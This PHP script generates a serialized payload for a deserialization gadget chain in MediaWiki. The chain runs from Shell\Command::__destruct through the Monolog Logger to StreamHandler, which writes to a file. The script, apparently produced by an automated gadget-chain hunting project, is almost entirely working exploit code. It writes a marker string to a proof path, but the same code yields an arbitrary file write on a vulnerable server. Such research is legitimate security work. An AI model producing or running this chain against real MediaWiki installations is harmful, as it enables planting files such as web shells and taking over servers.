<?php
/**
 * PHP deserialization-chain payload generator
 * project: mediawiki  chain: fw-4
 * chain: MediaWiki\Shell\Command::__destruct → logger->warning` → `Logger::addRecord` → `StreamHandler::write → fopen` + `fwrite
 *
 * Complete PHP source: stub classes + __props property-name order table rebuild the object graph;
 * hunt_ws() serializes with manifest semantics (enums not deduped, object handles deduped as r:n); output is byte-identical to the manifest payload.
 * usage: php gen_fw-4.php > payload.ser
 */

namespace MediaWiki\Shell {
#[\AllowDynamicProperties]
class Command {
    public $command;
    public $everExecuted;
    public $method;
    public $logger;
    public $executor;
}
}

namespace Monolog {
#[\AllowDynamicProperties]
class Logger {
    public $name;
    public $handlers;
    public $processors;
    public $microsecondTimestamps;
    public $timezone;
    public $exceptionHandler;
    public $logDepth;
    public $detectCycles;
}
}

namespace Monolog\Handler {
#[\AllowDynamicProperties]
class StreamHandler {
    public $streamChunkSize;
    public $stream;
    public $url;
    public $errorMessage;
    public $filePermission;
    public $useLocking;
    public $fileOpenMode;
    public $dirCreated;
    public $retrying;
    public $level;
    public $bubble;
    public $processors;
    public $formatter;
}
}

namespace {
define('HUNT_ENUM_DEDUP', false); // this chain: enums not deduped (repeated E:)
$BOOT = \getenv('HUNT_BOOT') ?: "/data/phpggc-hunt/projects/mediawiki/exh/gen/bootstrap.php";
require $BOOT; // custom bootstrap: loaded directly
\ini_set('display_errors', 'stderr'); // errors to stderr; stdout carries only the payload

function setp($o, string $prop, $v): void {
    // 1) reflection write (works for internal classes / private props)
    foreach ([$o, "getParent"] as $_) {}
    try {
        $rp = new ReflectionProperty($o, $prop);
        $rp->setAccessible(true);
        $rp->setValue($o, $v);
        return;
    } catch (\Throwable $e) { }
    // 2) scoped closure (dynamic props)
    for ($c = new ReflectionClass($o); $c; $c = $c->getParentClass()) {
        try {
            Closure::bind(function () use ($o, $prop, $v) { $o->{$prop} = $v; }, $o, $c->getName())->__invoke();
            return;
        } catch (\Throwable $e) { }
    }
    // 3) direct assignment (when the internal class allows dynamic props)
    try { $o->{$prop} = $v; return; } catch (\Throwable $e) { }
    throw new RuntimeException("setp failed: " . get_class($o) . "::$prop");
}
class SOBJ { public $cn; public $props; public function __construct(string $c, array $p) { $this->cn = $c; $this->props = $p; } }
class DT { public $frag; public function __construct(string $f) { $this->frag = $f; } }
class EH { public $enum; public function __construct($e) { $this->enum = $e; } }
function enum_of($e) { return new EH($e); }
function hunt_ws($v, ?array &$seen = null, int &$n = 1): string {
    // manifest-semantics serialization: every value counted; enums emit full E: (not deduped); objects deduped by handle (second time r:n);
    // arrays always fully output; object properties follow the __props table (mangled names emitted as-is).
    if ($seen === null) $seen = [];
    $n++;
    if ($v === null) return 'N;';
    if (is_bool($v)) return $v ? 'b:1;' : 'b:0;';
    if (is_int($v)) return 'i:' . $v . ';';
    if (is_float($v) || is_string($v)) return serialize($v);
    if ($v instanceof DT) {
        $dk = 'dt:' . spl_object_id($v);
        if (isset($seen[$dk])) return 'r:' . $seen[$dk] . ';';
        $seen[$dk] = $n - 1;
        return $v->frag;
    }
    if ($v instanceof SOBJ) {
        // real-class wrapper: emit original manifest keys/values (unserialize maps them back onto real class props)
        $key = 'sobj:' . spl_object_id($v);
        if (isset($seen[$key])) return 'r:' . $seen[$key] . ';';
        $seen[$key] = $n - 1;
        $out = 'O:' . strlen($v->cn) . ':"' . $v->cn . '":' . count($v->props) . ':{';
        foreach ($v->props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    if ($v instanceof EH) {
        // enum wrapper: each payload node gets its own wrapper => full E:; r: refs share one wrapper => r:n
        $ek = 'eh:' . spl_object_id($v);
        if (isset($seen[$ek])) return 'r:' . $seen[$ek] . ';';
        $seen[$ek] = $n - 1;
        return serialize($v->enum);
    }
    if ($v instanceof \UnitEnum) return serialize($v);
    if (is_array($v)) {
        $out = 'a:' . count($v) . ':{';
        foreach ($v as $k => $val) $out .= serialize($k) . hunt_ws($val, $seen, $n);
        return $out . '}';
    }
    if (is_object($v)) {
        $key = spl_object_id($v);
        if (isset($seen[$key])) { return 'r:' . $seen[$key] . ';'; } // an r: occurrence itself takes a slot (already +1 on entry)
        $seen[$key] = $n - 1;
        if ($v instanceof \Serializable && !$v instanceof \UnitEnum) {
            $cn = get_class($v);
            if (!method_exists($cn, '__serialize')) {
                $data = $v->serialize();
                return 'C:' . strlen($cn) . ':"' . $cn . '":' . strlen($data) . ':{' . $data . '}';
            }
        }
        $cn = get_class($v);
        if (method_exists($cn, '__serialize') && !property_exists($v, '__props')) {
            // real-class __serialize: delegate to PHP native handling (incl. refs/enums)
            return serialize($v);
        }
        if (property_exists($v, '__props') && is_array($v->__props)) {
            $names = $v->__props;
            $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($names) . ':{';
            foreach ($names as $raw) {
                $sn = is_int($raw) ? 'p' . $raw : preg_replace('/[^A-Za-z0-9_]/', '_', preg_replace('/^\x00[^\x00]*\x00|^\x00\*\x00/', '', $raw));
                $val = $v->{$sn} ?? null;
                $out .= serialize($raw) . hunt_ws($val, $seen, $n);
            }
            return $out . '}';
        }
        $props = (array) $v;
        $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($props) . ':{';
        foreach ($props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    throw new RuntimeException('hunt_ws: unsupported type');
}

// ---------- object graph construction ----------
$v1 = (new \ReflectionClass('MediaWiki\\Shell\\Command'))->newInstanceWithoutConstructor();
$v1->__props = ["\x00Shellbox\\Command\\Command\x00command", "\x00MediaWiki\\Shell\\Command\x00everExecuted", "\x00MediaWiki\\Shell\\Command\x00method", "\x00*\x00logger", "\x00*\x00executor"];
setp($v1, "command", "HUNT_FW_mediawiki-4 content via Shell\\Command::__destruct");
setp($v1, "everExecuted", false);
setp($v1, "method", null);
$v5 = (new \ReflectionClass('Monolog\\Logger'))->newInstanceWithoutConstructor();
$v5->__props = ["name", "handlers", "processors", "microsecondTimestamps", "timezone", "exceptionHandler", "logDepth", "detectCycles"];
setp($v5, "name", "exh");
$v8 = (new \ReflectionClass('Monolog\\Handler\\StreamHandler'))->newInstanceWithoutConstructor();
$v8->__props = ["\x00*\x00streamChunkSize", "\x00*\x00stream", "\x00*\x00url", "\x00Monolog\\Handler\\StreamHandler\x00errorMessage", "\x00*\x00filePermission", "\x00*\x00useLocking", "\x00*\x00fileOpenMode", "\x00Monolog\\Handler\\StreamHandler\x00dirCreated", "\x00Monolog\\Handler\\StreamHandler\x00retrying", "\x00*\x00level", "\x00*\x00bubble", "\x00*\x00processors", "\x00*\x00formatter"];
setp($v8, "streamChunkSize", 65536);
setp($v8, "stream", null);
setp($v8, "url", "/data/phpggc-hunt/projects/mediawiki/exh/proof/fw-4.raw");
setp($v8, "errorMessage", null);
setp($v8, "filePermission", null);
setp($v8, "useLocking", false);
setp($v8, "fileOpenMode", "w");
setp($v8, "dirCreated", null);
setp($v8, "retrying", false);
setp($v8, "level", 0);
setp($v8, "bubble", true);
setp($v8, "processors", []);
setp($v8, "formatter", null);
setp($v5, "handlers", [0 => $v8]);
setp($v5, "processors", []);
setp($v5, "microsecondTimestamps", true);
$v24 = new \DateTimeZone("UTC");
setp($v5, "timezone", $v24);
setp($v5, "exceptionHandler", null);
setp($v5, "logDepth", 0);
setp($v5, "detectCycles", false);
setp($v1, "logger", $v5);
setp($v1, "executor", null);

echo hunt_ws($v1);
}
